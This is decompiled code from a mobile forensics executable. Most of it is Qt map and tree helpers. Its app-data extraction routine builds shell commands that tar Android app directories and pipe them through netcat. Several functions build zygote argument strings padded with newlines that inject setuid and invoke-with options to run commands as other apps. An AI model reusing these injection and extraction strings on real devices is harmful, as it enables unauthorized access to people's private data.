  this = FUN_1403bc5b0(param_2,param_1 + 6,(QString *)(param_1 + 8),(QMapNodeBase *)0x0,false);
  QMapNodeBase::setColor(this,*param_1 & 1);
  if (*(Color **)(param_1 + 2) == (Color *)0x0) {
    *(undefined8 *)(this + 8) = 0;
  }
  else {
    pQVar1 = FUN_1403bc430(*(Color **)(param_1 + 2),param_2);
    *(QMapNodeBase **)(this + 8) = pQVar1;
    QMapNodeBase::setParent(pQVar1,this);
  }
  if (*(Color **)(param_1 + 4) != (Color *)0x0) {
    pQVar1 = FUN_1403bc430(*(Color **)(param_1 + 4),param_2);
    *(QMapNodeBase **)(this + 0x10) = pQVar1;
    QMapNodeBase::setParent(pQVar1,this);
    return this;
  }
  *(undefined8 *)(this + 0x10) = 0;
  return this;
}


/* [VA: 0x1403bc4f0 | MOBILeditForensic.exe.c:603415] */
QMapNodeBase * FUN_1403bc4f0(Color *param_1,QMapDataBase *param_2)

{
  QMapNodeBase *this;
  QMapNodeBase *pQVar1;
  
  this = FUN_1403bc620(param_2,(QString *)(param_1 + 6),param_1 + 8,(QMapNodeBase *)0x0,false);
  QMapNodeBase::setColor(this,*param_1 & 1);
  if (*(Color **)(param_1 + 2) == (Color *)0x0) {
    *(undefined8 *)(this + 8) = 0;
  }
  else {
    pQVar1 = FUN_1403bc4f0(*(Color **)(param_1 + 2),param_2);
    *(QMapNodeBase **)(this + 8) = pQVar1;
    QMapNodeBase::setParent(pQVar1,this);
  }
  if (*(Color **)(param_1 + 4) != (Color *)0x0) {
    pQVar1 = FUN_1403bc4f0(*(Color **)(param_1 + 4),param_2);
    *(QMapNodeBase **)(this + 0x10) = pQVar1;
    QMapNodeBase::setParent(pQVar1,this);
    return this;
  }
  *(undefined8 *)(this + 0x10) = 0;
  return this;
}


/* [VA: 0x1403bc5b0 | MOBILeditForensic.exe.c:603443] */
QMapNodeBase *
FUN_1403bc5b0(QMapDataBase *param_1,undefined4 *param_2,QString *param_3,QMapNodeBase *param_4,
             bool param_5)

{
  QMapNodeBase *pQVar1;
  
  pQVar1 = QMapDataBase::createNode(param_1,0x28,8,param_4,param_5);
  *(undefined4 *)(pQVar1 + 0x18) = *param_2;
  QString::QString((QString *)(pQVar1 + 0x20),param_3);
  return pQVar1;
}


/* [VA: 0x1403bc620 | MOBILeditForensic.exe.c:603458] */
QMapNodeBase *
FUN_1403bc620(QMapDataBase *param_1,QString *param_2,undefined4 *param_3,QMapNodeBase *param_4,
             bool param_5)

{
  QMapNodeBase *pQVar1;
  
  pQVar1 = QMapDataBase::createNode(param_1,0x28,8,param_4,param_5);
  QString::QString((QString *)(pQVar1 + 0x18),param_2);
  *(undefined4 *)(pQVar1 + 0x20) = *param_3;
  return pQVar1;
}


/* [VA: 0x1403bc690 | MOBILeditForensic.exe.c:603473] */
void FUN_1403bc690(QMapDataBase *param_1)

{
  longlong lVar1;
  
  lVar1 = *(longlong *)(param_1 + 0x10);
  if (lVar1 != 0) {
    QString::~QString((QString *)(lVar1 + 0x20));
    if (*(longlong *)(lVar1 + 8) != 0) {
      FUN_1403bc770(*(longlong *)(lVar1 + 8));
    }
    if (*(longlong *)(lVar1 + 0x10) != 0) {
      FUN_1403bc770(*(longlong *)(lVar1 + 0x10));
    }
    QMapDataBase::freeTree(param_1,*(QMapNodeBase **)(param_1 + 0x10),8);
  }
                    // WARNING: Could not recover jumptable at 0x0001403bc6ec. Too many branches
                    // WARNING: Treating indirect jump as call
  QMapDataBase::freeData(param_1);
  return;
}


/* [VA: 0x1403bc700 | MOBILeditForensic.exe.c:603497] */
void FUN_1403bc700(QMapDataBase *param_1)

{
  longlong lVar1;
  
  lVar1 = *(longlong *)(param_1 + 0x10);
  if (lVar1 != 0) {
    QString::~QString((QString *)(lVar1 + 0x18));
    if (*(longlong *)(lVar1 + 8) != 0) {
      FUN_1403bc7b0(*(longlong *)(lVar1 + 8));
    }
    if (*(longlong *)(lVar1 + 0x10) != 0) {
      FUN_1403bc7b0(*(longlong *)(lVar1 + 0x10));
    }
    QMapDataBase::freeTree(param_1,*(QMapNodeBase **)(param_1 + 0x10),8);
  }
                    // WARNING: Could not recover jumptable at 0x0001403bc75c. Too many branches
                    // WARNING: Treating indirect jump as call
  QMapDataBase::freeData(param_1);
  return;
}


/* [VA: 0x1403bc770 | MOBILeditForensic.exe.c:603521] */
void FUN_1403bc770(longlong param_1)

{
  do {
    QString::~QString((QString *)(param_1 + 0x20));
    if (*(longlong *)(param_1 + 8) != 0) {
      FUN_1403bc770(*(longlong *)(param_1 + 8));
    }
    param_1 = *(longlong *)(param_1 + 0x10);
  } while (param_1 != 0);
  return;
}


/* [VA: 0x1403bc7b0 | MOBILeditForensic.exe.c:603536] */
void FUN_1403bc7b0(longlong param_1)

{
  do {
    QString::~QString((QString *)(param_1 + 0x18));
    if (*(longlong *)(param_1 + 8) != 0) {
      FUN_1403bc7b0(*(longlong *)(param_1 + 8));
    }
    param_1 = *(longlong *)(param_1 + 0x10);
  } while (param_1 != 0);
  return;
}


/* [VA: 0x1403bc830 | MOBILeditForensic.exe.c:603551] */
longlong FUN_1403bc830(longlong param_1,QString *param_2)

{
  bool bVar1;
  longlong lVar2;
  longlong lVar3;
  longlong lVar4;
  
  if (*(longlong *)(param_1 + 0x10) != 0) {
    lVar4 = 0;
    lVar2 = *(longlong *)(param_1 + 0x10);
    do {
      bVar1 = operator<((QString *)(lVar2 + 0x18),param_2);
      if (bVar1) {
        lVar3 = *(longlong *)(lVar2 + 0x10);
      }
      else {
        lVar3 = *(longlong *)(lVar2 + 8);
        lVar4 = lVar2;
      }
      lVar2 = lVar3;
    } while (lVar3 != 0);
    if (lVar4 != 0) {
      bVar1 = operator<(param_2,(QString *)(lVar4 + 0x18));
      if (bVar1) {
        return 0;
      }
      return lVar4;
    }
  }
  return 0;
}


/* [VA: 0x1403bc8c0 | MOBILeditForensic.exe.c:603586] */
void FUN_1403bc8c0(undefined8 *param_1,QString *param_2,longlong *param_3)

{
  FUN_1403bc8d0((longlong *)*param_1,param_2,param_3);
  return;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address


/* [VA: 0x1403bc8d0 | MOBILeditForensic.exe.c:603597] */
ulonglong FUN_1403bc8d0(longlong *param_1,QString *param_2,longlong *param_3)

{
  int iVar1;
  int iVar2;
  code *pcVar3;
  char cVar4;
  longlong lVar5;
  undefined8 *puVar6;
  QTextStream *this;
  ulonglong uVar7;
  undefined2 *puVar8;
  QString *pQVar9;
  undefined8 uVar10;
  QArrayData *pQVar11;
  longlong lVar12;
  QArrayData *pQVar13;
  QByteArray *pQVar14;
  QByteArray *pQVar15;
  longlong *plVar16;
  TypeDescriptor *pTVar17;
  char *pcVar18;
  ulong uVar19;
  QArrayData *local_res8;
  QString *local_res10;
  QTypedArrayData<> *local_res20;
  undefined4 uVar20;
  undefined2 uVar21;
  QTypedArrayData<> *local_288;
  QTypedArrayData<> *local_280;
  QArrayData *local_278;
  undefined4 uStack_270;
  undefined4 uStack_26c;
  QArrayData *local_268;
  undefined8 uStack_260;
  QByteArray local_258 [8];
  QByteArray local_250 [8];
  QTypedArrayData<> *local_248;
  QChar local_240 [8];
  QString local_238 [8];
  QString local_230 [8];
  QTypedArrayData<> *local_228;
  QTypedArrayData<> *local_220;
  QTypedArrayData<> *local_218;
  QTypedArrayData<> *local_210;
  QTypedArrayData<> *local_208;
  QString local_200 [8];
  QTypedArrayData<> *local_1f8;
  QTypedArrayData<> *local_1f0;
  QByteArray local_1e8 [8];
  QByteArray local_1e0 [8];
  QArrayData *local_1d8;
  QChar *pQStack_1d0;
  QTypedArrayData<> *local_1c8;
  QChar local_1c0 [8];
  QArrayData *local_1b8;
  QChar *pQStack_1b0;
  undefined1 *local_1a8;
  undefined1 *local_1a0;
  QChar *pQStack_198;
  undefined8 local_190;
  TypeDescriptor local_188;
  undefined8 local_178;
  undefined1 local_170 [8];
  longlong local_168;
  QChar *pQStack_160;
  undefined1 local_158 [8];
  undefined1 **local_150;
  QChar *pQStack_148;
  QArrayData *local_140;
  QChar *pQStack_138;
  undefined1 **local_130;
  QChar *pQStack_128;
  longlong local_120;
  QChar *pQStack_118;
  QArrayData *local_108;
  undefined8 uStack_100;
  undefined1 *local_f8;
  QChar *pQStack_f0;
  longlong local_e8;
  QChar *pQStack_e0;
  QChar *local_d8;
  undefined1 *local_d0;
  undefined1 *local_c8;
  undefined1 **local_c0;
  undefined8 local_b8;
  undefined8 local_90 [5];
  undefined8 local_68 [6];
  
  local_res10 = param_2;
  lVar5 = FUN_1400e1f80();
  uVar20 = 0;
  puVar6 = FUN_140565240(lVar5,&local_res8,5,
                         "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                         ,0x1a6);
  this = QTextStream::operator<<((QTextStream *)*puVar6,"Reading app data: ");
  QTextStream::operator<<(this,param_2);
  if (local_res8 != (QArrayData *)0x0) {
    (*(code *)**(undefined8 **)local_res8)(local_res8,1);
  }
  plVar16 = (longlong *)param_1[0xb];
  if (plVar16 == (longlong *)0x0) {
    QString::QString((QString *)&local_res8,"Engine is not initialized");
    FUN_14010a2a0(local_90,(QString *)&local_res8);
                    // WARNING: Subroutine does not return
    _CxxThrowException(local_90,(ThrowInfo *)&DAT_1434a1fe0);
  }
  uVar7 = (**(code **)(*plVar16 + 0x30))(plVar16,param_2);
  local_res8 = (QArrayData *)CONCAT71(local_res8._1_7_,(char)uVar7);
  uVar19 = 0x138d;
  do {
    uVar21 = (undefined2)((uint)uVar20 >> 0x10);
    plVar16 = (longlong *)param_1[0xb];
    pcVar3 = *(code **)(*plVar16 + 0x10);
    if ((char)uVar7 == '\0') {
      local_1f8 = QString::fromAscii_helper("echo 0 > %1/%2; > %1/%3",0x17);
      iVar1 = *(int *)(local_1f8 + 4);
      uStack_100 = QString::data((QString *)&local_1f8);
      local_108 = (QArrayData *)(longlong)iVar1;
      local_210 = QString::fromAscii_helper("unlockingData",0xd);
      iVar1 = *(int *)(local_210 + 4);
      pQStack_1b0 = QString::data((QString *)&local_210);
      local_1c0[0] = (QChar)0x2;
      local_1b8 = (QArrayData *)(longlong)iVar1;
      local_140 = (QArrayData *)(longlong)iVar1;
      pQStack_138 = pQStack_1b0;
      local_218 = QString::fromAscii_helper("unlockingStatus",0xf);
      iVar1 = *(int *)(local_218 + 4);
      pQStack_148 = QString::data((QString *)&local_218);
      local_158[0] = 2;
      local_150 = (undefined1 **)(longlong)iVar1;
      local_130 = (undefined1 **)(longlong)iVar1;
      pQStack_128 = pQStack_148;
      local_220 = QString::fromAscii_helper("/data/data/com.compelson.mefconnector",0x25);
      iVar1 = *(int *)(local_220 + 4);
      pQStack_160 = QString::data((QString *)&local_220);
      local_170[0] = 2;
      local_1a8 = local_170;
      local_1a0 = local_158;
      pQStack_198 = local_1c0;
      local_190 = 0;
      local_278 = local_108;
      uStack_270 = (undefined4)uStack_100;
      uStack_26c = uStack_100._4_4_;
      local_168 = (longlong)iVar1;
      local_120 = (longlong)iVar1;
      pQStack_118 = pQStack_160;
      QtPrivate::argToQString(local_200,&local_278,3,&local_1a8);
      QString::~QString((QString *)&local_220);
      QString::~QString((QString *)&local_218);
      QString::~QString((QString *)&local_210);
      local_208 = QString::fromAscii_helper("com.compelson.mefconnector",0x1a);
      (*pcVar3)(plVar16,&local_208,local_200);
      QString::~QString((QString *)&local_208);
      QString::~QString(local_200);
      QString::~QString((QString *)&local_1f8);
      lVar5 = param_1[0xb];
      QByteArray::QByteArray(local_258,"0",-1);
      pQVar11 = QArrayData::allocate(8,8,1,0);
      local_278 = pQVar11;
      if (pQVar11 == (QArrayData *)0x0) {
        qBadAlloc();
        lVar12 = _DAT_00000010;
      }
      else {
        lVar12 = *(longlong *)(pQVar11 + 0x10);
      }
      pQVar13 = pQVar11 + lVar12;
      pQVar15 = local_258;
      do {
        pQVar14 = pQVar15 + 8;
        QByteArray::QByteArray((QByteArray *)pQVar13,pQVar15);
        pQVar13 = (QArrayData *)(pQVar13 + 8);
        pQVar15 = pQVar14;
      } while (pQVar14 != local_250);
      *(undefined4 *)(pQVar11 + 4) = 1;
      uVar10 = FUN_1403c0b90(lVar5,(longlong *)&local_278,3000);
      pQVar11 = local_278;
      if (*(int *)local_278 == 0) {
LAB_1403bcd57:
        pQVar14 = (QByteArray *)
                  (local_278 +
                  *(longlong *)(local_278 + 0x10) + (longlong)*(int *)(local_278 + 4) * 8);
        for (pQVar15 = (QByteArray *)(local_278 + *(longlong *)(local_278 + 0x10));
            pQVar15 != pQVar14; pQVar15 = pQVar15 + 8) {
          QByteArray::~QByteArray(pQVar15);
        }
        QArrayData::deallocate(pQVar11,8,8);
      }
      else if (*(int *)local_278 != -1) {
        LOCK();
        *(int *)local_278 = *(int *)local_278 + -1;
        UNLOCK();
        if (*(int *)local_278 == 0) goto LAB_1403bcd57;
      }
      plVar16 = (longlong *)0x1;
      pTVar17 = (TypeDescriptor *)~QByteArray_exref;
      _eh_vector_destructor_iterator_(local_258,8,1,~QByteArray_exref);
      param_2 = local_res10;
      if ((char)uVar10 != '\0') {
        plVar16 = (longlong *)param_1[0xb];
        pcVar3 = *(code **)(*plVar16 + 0x10);
        local_288 = QString::fromAscii_helper
                              ("echo 1 > %1/%2;tar -C /data/data/%4 -c . > %1/%3;echo 2 > %1/%2",
                               0x3f);
        iVar1 = *(int *)(local_288 + 4);
        uStack_260 = QString::data((QString *)&local_288);
        pQVar9 = local_res10;
        iVar2 = *(int *)(*(longlong *)local_res10 + 4);
        local_268 = (QArrayData *)(longlong)iVar1;
        pQStack_198 = QString::data(local_res10);
        local_1a8 = (undefined1 *)CONCAT71(local_1a8._1_7_,2);
        local_1a0 = (undefined1 *)(longlong)iVar2;
        local_f8 = (undefined1 *)(longlong)iVar2;
        pQStack_f0 = pQStack_198;
        local_248 = QString::fromAscii_helper("unlockingData",0xd);
        iVar1 = *(int *)(local_248 + 4);
        pQStack_160 = QString::data((QString *)&local_248);
        local_170[0] = 2;
        local_168 = (longlong)iVar1;
        local_e8 = (longlong)iVar1;
        pQStack_e0 = pQStack_160;
        local_1c8 = QString::fromAscii_helper("unlockingStatus",0xf);
        iVar1 = *(int *)(local_1c8 + 4);
        local_188.spare = QString::data((QString *)&local_1c8);
        local_158[0] = 2;
        local_188.pVFTable = (undefined1 **)(longlong)iVar1;
        local_150 = (undefined1 **)(longlong)iVar1;
        pQStack_148 = local_188.spare;
        local_1f0 = QString::fromAscii_helper("/data/data/com.compelson.mefconnector",0x25);
        iVar1 = *(int *)(local_1f0 + 4);
        pQStack_1d0 = QString::data((QString *)&local_1f0);
        local_1c0[0] = (QChar)0x2;
        local_d8 = local_1c0;
        local_d0 = local_158;
        local_c8 = local_170;
        local_c0 = &local_1a8;
        local_b8 = 0;
        local_278 = local_268;
        uStack_270 = (undefined4)uStack_260;
        uStack_26c = uStack_260._4_4_;
        local_1d8 = (QArrayData *)(longlong)iVar1;
        local_1b8 = (QArrayData *)(longlong)iVar1;
        pQStack_1b0 = pQStack_1d0;
        QtPrivate::argToQString(&local_280,&local_278,4,&local_d8);
        QString::~QString((QString *)&local_1f0);
        QString::~QString((QString *)&local_1c8);
        QString::~QString((QString *)&local_248);
        cVar4 = (*pcVar3)(plVar16,pQVar9,&local_280);
        QString::~QString((QString *)&local_280);
        QString::~QString((QString *)&local_288);
        if (cVar4 == '\0') {
          lVar5 = FUN_1400e1f80();
          pcVar18 = 
          "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp";
          uVar10 = 5;
          puVar6 = FUN_140565240(lVar5,&local_res8,5,
                                 "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                                 ,0x1bc);
          QTextStream::operator<<((QTextStream *)*puVar6,"Cannot start connector command");
          if (local_res8 != (QArrayData *)0x0) {
            (*(code *)**(undefined8 **)local_res8)();
          }
          (**(code **)(*param_3 + 0x20))(param_3);
          uVar7 = FUN_1403bf710(param_1,'\0',uVar10,(TypeDescriptor *)pcVar18);
          goto LAB_1403bd1c3;
        }
        lVar5 = param_1[0xb];
        QByteArray::QByteArray(local_1e8,"1",-1);
        QByteArray::QByteArray(local_1e0,"2",-1);
        pQVar11 = QArrayData::allocate(8,8,2,0);
        local_278 = pQVar11;
        if (pQVar11 == (QArrayData *)0x0) {
          qBadAlloc();
          lVar12 = _DAT_00000010;
        }
        else {
          lVar12 = *(longlong *)(pQVar11 + 0x10);
        }
        pQVar13 = pQVar11 + lVar12;
        pQVar15 = local_1e8;
        do {
          pQVar14 = pQVar15 + 8;
          QByteArray::QByteArray((QByteArray *)pQVar13,pQVar15);
          pQVar13 = (QArrayData *)(pQVar13 + 8);
          pQVar15 = pQVar14;
        } while (pQVar14 != (QByteArray *)&local_1d8);
        *(undefined4 *)(pQVar11 + 4) = 2;
        uVar10 = FUN_1403c0b90(lVar5,(longlong *)&local_278,3000);
        pQVar11 = local_278;
        if (*(int *)local_278 == 0) {
LAB_1403bd0da:
          pQVar14 = (QByteArray *)
                    (local_278 +
                    *(longlong *)(local_278 + 0x10) + (longlong)*(int *)(local_278 + 4) * 8);
          for (pQVar15 = (QByteArray *)(local_278 + *(longlong *)(local_278 + 0x10));
              pQVar15 != pQVar14; pQVar15 = pQVar15 + 8) {
            QByteArray::~QByteArray(pQVar15);
          }
          QArrayData::deallocate(pQVar11,8,8);
        }
        else if (*(int *)local_278 != -1) {
          LOCK();
          *(int *)local_278 = *(int *)local_278 + -1;
          UNLOCK();
          if (*(int *)local_278 == 0) goto LAB_1403bd0da;
        }
        plVar16 = (longlong *)0x2;
        pTVar17 = (TypeDescriptor *)~QByteArray_exref;
        _eh_vector_destructor_iterator_(local_1e8,8,2,~QByteArray_exref);
        param_2 = local_res10;
        if ((char)uVar10 != '\0') {
          lVar5 = param_1[0xb];
          QByteArray::QByteArray(local_250,"2",-1);
          pQVar11 = QArrayData::allocate(8,8,1,0);
          local_res8 = pQVar11;
          if (pQVar11 == (QArrayData *)0x0) {
            qBadAlloc();
            lVar12 = _DAT_00000010;
          }
          else {
            lVar12 = *(longlong *)(pQVar11 + 0x10);
          }
          pQVar13 = pQVar11 + lVar12;
          pQVar15 = local_250;
          do {
            pQVar14 = pQVar15 + 8;
            QByteArray::QByteArray((QByteArray *)pQVar13,pQVar15);
            pQVar13 = (QArrayData *)(pQVar13 + 8);
            pQVar15 = pQVar14;
          } while (pQVar14 != (QByteArray *)&local_248);
          *(undefined4 *)(pQVar11 + 4) = 1;
          uVar10 = FUN_1403c0b90(lVar5,(longlong *)&local_res8,300000);
          FUN_140388800(&local_res8);
          plVar16 = (longlong *)0x1;
          pTVar17 = (TypeDescriptor *)~QByteArray_exref;
          _eh_vector_destructor_iterator_(local_250,8,1,~QByteArray_exref);
          if ((char)uVar10 == '\0') {
LAB_1403bd49c:
            (**(code **)(*param_3 + 0x20))(param_3);
            FUN_1403bf710(param_1,'\0',plVar16,pTVar17);
            uVar7 = (**(code **)(*(longlong *)param_1[0xb] + 0x38))
                              ((longlong *)param_1[0xb],local_res10);
            if ((char)uVar7 != '\0') {
              QString::QString((QString *)&local_res8,"Cannot read app data");
              FUN_14010a2a0(local_68,(QString *)&local_res8);
                    // WARNING: Subroutine does not return
              _CxxThrowException(local_68,(ThrowInfo *)&DAT_1434a1fe0);
            }
LAB_1403bd1c3:
            uVar7 = uVar7 & 0xffffffffffffff00;
          }
          else {
            lVar5 = param_1[0xb];
            local_280 = QString::fromAscii_helper("%1/%2",5);
            iVar1 = *(int *)(local_280 + 4);
            pQStack_1d0 = QString::data((QString *)&local_280);
            local_1d8 = (QArrayData *)(longlong)iVar1;
            local_res20 = QString::fromAscii_helper("unlockingData",0xd);
            iVar1 = *(int *)(local_res20 + 4);
            uStack_260 = QString::data((QString *)&local_res20);
            local_1c0[0] = (QChar)0x2;
            local_268 = (QArrayData *)(longlong)iVar1;
            local_1b8 = (QArrayData *)(longlong)iVar1;
            pQStack_1b0 = uStack_260;
            local_res8 = (QArrayData *)
                         QString::fromAscii_helper("/data/data/com.compelson.mefconnector",0x25);
            iVar1 = *(int *)(local_res8 + 4);
            pQStack_198 = QString::data((QString *)&local_res8);
            local_1a8 = (undefined1 *)CONCAT71(local_1a8._1_7_,2);
            local_188.pVFTable = &local_1a8;
            local_188.spare = local_1c0;
            local_178 = 0;
            local_268 = local_1d8;
            uStack_260 = pQStack_1d0;
            pTVar17 = &local_188;
            local_1a0 = (undefined1 *)(longlong)iVar1;
            QtPrivate::argToQString(&local_288,&local_268,2);
            QString::~QString((QString *)&local_res8);
            QString::~QString((QString *)&local_res20);
            FUN_1403bf260(lVar5,(QString *)&local_288,param_3);
            QString::~QString((QString *)&local_288);
            QString::~QString((QString *)&local_280);
            plVar16 = param_3;
LAB_1403bd41f:
            uVar10 = FUN_1403bf710(param_1,'\0',plVar16,pTVar17);
            uVar7 = CONCAT71((int7)((ulonglong)uVar10 >> 8),1);
          }
          return uVar7;
        }
      }
    }
    else {
      local_228 = QString::fromAscii_helper
                            ("tar -C /data/data/%1 -c . | netcat -s 127.0.0.1 -p %2 -l",0x38);
      puVar8 = (undefined2 *)QChar::QChar((QChar *)&local_res20,0x20);
      pQVar9 = (QString *)
               QString::arg((QString *)&local_228,local_230,param_2,0,CONCAT22(uVar21,*puVar8));
      puVar8 = (undefined2 *)QChar::QChar(local_240,0x20);
      uVar20 = 0;
      uVar10 = QString::arg(pQVar9,local_238,uVar19,0,10,*puVar8);
      cVar4 = (*pcVar3)(plVar16,param_2,uVar10);
      QString::~QString(local_238);
      QString::~QString(local_230);
      QString::~QString((QString *)&local_228);
      if (cVar4 == '\0') {
        lVar5 = FUN_1400e1f80();
        puVar6 = FUN_140565240(lVar5,&local_res8,5,
                               "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                               ,0x1af);
        QTextStream::operator<<((QTextStream *)*puVar6,"Cannot start netcat command");
        if (local_res8 != (QArrayData *)0x0) {
          (*(code *)**(undefined8 **)local_res8)(local_res8,1);
        }
        uVar7 = (**(code **)(*param_3 + 0x20))(param_3);
        goto LAB_1403bd1c3;
      }
      pTVar17 = (TypeDescriptor *)0x493e0;
      plVar16 = param_3;
      uVar10 = FUN_1403bf490(param_1[0xb],uVar19,param_3,300000);
      if ((char)uVar10 != '\0') goto LAB_1403bd41f;
    }
    if (2 < (int)(uVar19 - 0x138c)) goto LAB_1403bd49c;
    uVar7 = (ulonglong)local_res8 & 0xff;
    uVar19 = uVar19 + 1;
  } while( true );
}


/* [VA: 0x1403bd550 | MOBILeditForensic.exe.c:604027] */
QString * FUN_1403bd550(undefined8 param_1,QString *param_2,QString *param_3)

{
  QString::fromUtf8((char *)param_2,0x41909124);
  QString::append(param_2,param_3);
  return param_2;
}


/* [VA: 0x1403bd5b0 | MOBILeditForensic.exe.c:604037] */
QString * FUN_1403bd5b0(undefined8 param_1,QString *param_2,QString *param_3)

{
  undefined2 uVar1;
  undefined2 *puVar2;
  longlong *plVar3;
  QString *pQVar4;
  undefined8 uVar5;
  undefined7 uVar6;
  QChar local_res20 [8];
  QChar local_28 [4];
  undefined4 local_24;
  QTypedArrayData<> *local_20;
  QString local_18 [8];
  QString local_10 [8];
  
  local_24 = 0;
  local_20 = QString::fromAscii_helper("%1\n--set-api-denylist-exemptions\n",0x21);
  puVar2 = (undefined2 *)QChar::QChar(local_res20,'\n');
  uVar5 = 0xdac;
  QString::QString(param_2,0xdac,*puVar2);
  local_24 = 1;
  uVar6 = (undefined7)((ulonglong)uVar5 >> 8);
  puVar2 = (undefined2 *)QChar::QChar(local_res20,' ');
  uVar1 = *puVar2;
  puVar2 = (undefined2 *)QChar::QChar(local_28,CONCAT71(uVar6,0x20));
  plVar3 = (longlong *)QString::arg((QString *)&local_20,local_10,0xdad,0,10,*puVar2);
  pQVar4 = (QString *)QString::QString(local_18,0x1254 - *(int *)(*plVar3 + 4),uVar1);
  QString::append(param_2,pQVar4);
  QString::~QString(local_18);
  QString::~QString(local_10);
  QString::append(param_2,param_3);
  puVar2 = (undefined2 *)QChar::QChar(local_res20,',');
  pQVar4 = (QString *)QString::QString(local_10,0xdab,*puVar2);
  QString::append(param_2,pQVar4);
  QString::~QString(local_10);
  QString::append(param_2,"X");
  QString::~QString((QString *)&local_20);
  return param_2;
}


/* [VA: 0x1403bd710 | MOBILeditForensic.exe.c:604080] */
QString * FUN_1403bd710(longlong param_1,QString *param_2,QString *param_3,QString *param_4)

{
  int iVar1;
  bool bVar2;
  undefined2 *puVar3;
  QString *this;
  int iVar4;
  longlong lVar5;
  longlong lVar6;
  longlong lVar7;
  QChar local_res8 [8];
  longlong local_a8;
  undefined1 *local_a0;
  QChar *pQStack_98;
  undefined8 local_90;
  QTypedArrayData<> *local_88 [2];
  longlong local_78;
  QChar *pQStack_70;
  QString local_60 [8];
  undefined1 local_58 [8];
  longlong local_50;
  QChar *pQStack_48;
  undefined1 local_40 [8];
  undefined1 *local_38;
  QChar *pQStack_30;
  
  lVar5 = *(longlong *)(*(longlong *)(*(longlong *)(param_1 + 8) + 0x20) + 0x10);
  if (lVar5 != 0) {
    lVar7 = 0;
    do {
      bVar2 = operator<((QString *)(lVar5 + 0x18),param_3);
      if (bVar2) {
        lVar6 = *(longlong *)(lVar5 + 0x10);
      }
      else {
        lVar6 = *(longlong *)(lVar5 + 8);
        lVar7 = lVar5;
      }
      lVar5 = lVar6;
    } while (lVar6 != 0);
    if (lVar7 != 0) {
      bVar2 = operator<(param_3,(QString *)(lVar7 + 0x18));
      if (!bVar2) {
        iVar4 = *(int *)(lVar7 + 0x20);
        goto LAB_1403bd790;
      }
    }
  }
  iVar4 = 0;
LAB_1403bd790:
  FUN_1403bd8f0(param_1,(QString *)&local_a8,param_3);
  if ((iVar4 == 0) || (*(int *)(local_a8 + 4) == 0)) {
    QString::QString(param_2);
  }
  else {
    local_88[0] = QString::fromAscii_helper
                            ("7\n--runtime-args\n--setuid=%2\n--setgid=%2\n--runtime-flags=1\n--seinfo=%3\n--invoke-with\n%4;exit;"
                             ,0x5d);
    puVar3 = (undefined2 *)QChar::QChar(local_res8,0x20);
    this = (QString *)QString::arg((QString *)local_88,local_60,iVar4,0,10,*puVar3);
    iVar4 = *(int *)(*(longlong *)this + 4);
    pQStack_70 = QString::data(this);
    iVar1 = *(int *)(*(longlong *)param_4 + 4);
    local_78 = (longlong)iVar4;
    pQStack_98 = QString::data(param_4);
    local_40[0] = 2;
    iVar4 = *(int *)(local_a8 + 4);
    local_a0 = (undefined1 *)(longlong)iVar1;
    local_38 = (undefined1 *)(longlong)iVar1;
    pQStack_30 = pQStack_98;
    pQStack_48 = QString::data((QString *)&local_a8);
    local_58[0] = 2;
    local_a0 = local_58;
    pQStack_98 = (QChar *)local_40;
    local_90 = 0;
    local_50 = (longlong)iVar4;
    QtPrivate::argToQString(param_2,&local_78,2,&local_a0);
    QString::~QString(local_60);
    QString::~QString((QString *)local_88);
  }
  QString::~QString((QString *)&local_a8);
  return param_2;
}


/* [VA: 0x1403bd8f0 | MOBILeditForensic.exe.c:604167] */
QString * FUN_1403bd8f0(longlong param_1,QString *param_2,QString *param_3)

{
  int iVar1;
  Data *pDVar2;
  bool bVar3;
  QTypedArrayData<> *pQVar4;
  QString *pQVar5;
  undefined2 *puVar6;
  longlong lVar7;
  longlong lVar8;
  char *pcVar9;
  longlong lVar10;
  QString *pQVar11;
  longlong lVar12;
  QString local_res20 [8];
  Data *local_70;
  longlong local_68;
  QString local_60 [8];
  QTypedArrayData<> *local_58;
  QTypedArrayData<> *local_50;
  QTypedArrayData<> *local_48;
  QTypedArrayData<> *local_40;
  QTypedArrayData<> *local_38;
  QString local_30 [8];
  
  lVar12 = 0;
  bVar3 = QString::operator==(param_3,"com.compelson.mefconnector");
  if (bVar3) {
    pQVar4 = QString::fromAscii_helper(":targetSdkVersion=26",0x14);
    *(QTypedArrayData<> **)param_2 = pQVar4;
    return param_2;
  }
  lVar7 = *(longlong *)(*(longlong *)(*(longlong *)(param_1 + 8) + 0x20) + 0x10);
  lVar8 = lVar12;
  if (lVar7 == 0) {
LAB_1403bdcab:
    QString::QString(param_2);
    return param_2;
  }
  do {
    bVar3 = operator<((QString *)(lVar7 + 0x18),param_3);
    if (bVar3) {
      lVar10 = *(longlong *)(lVar7 + 0x10);
    }
    else {
      lVar10 = *(longlong *)(lVar7 + 8);
      lVar8 = lVar7;
    }
    lVar7 = lVar10;
  } while (lVar10 != 0);
  if (((lVar8 == 0) || (bVar3 = operator<(param_3,(QString *)(lVar8 + 0x18)), bVar3)) ||
     (iVar1 = *(int *)(lVar8 + 0x20), iVar1 < 1000)) goto LAB_1403bdcab;
  if (9999 < iVar1) {
    pQVar4 = QString::fromAscii_helper(":targetSdkVersion=28",0x14);
    *(QTypedArrayData<> **)param_2 = pQVar4;
    return param_2;
  }
  QString::QString((QString *)&local_68);
  lVar7 = *(longlong *)(param_1 + 8);
  pQVar5 = (QString *)QString::QString(local_res20);
  lVar7 = *(longlong *)(*(longlong *)(lVar7 + 0x28) + 0x10);
  if (lVar7 != 0) {
    do {
      if (*(int *)(lVar7 + 0x18) < iVar1) {
        lVar8 = *(longlong *)(lVar7 + 0x10);
      }
      else {
        lVar8 = *(longlong *)(lVar7 + 8);
        lVar12 = lVar7;
      }
      lVar7 = lVar8;
    } while (lVar8 != 0);
    if ((lVar12 != 0) && (*(int *)(lVar12 + 0x18) <= iVar1)) {
      pQVar5 = (QString *)(lVar12 + 0x20);
    }
  }
  QString::QString(local_60,pQVar5);
  QString::~QString(local_res20);
  local_50 = QString::fromAscii_helper("system",6);
  local_48 = QString::fromAscii_helper("nfc",3);
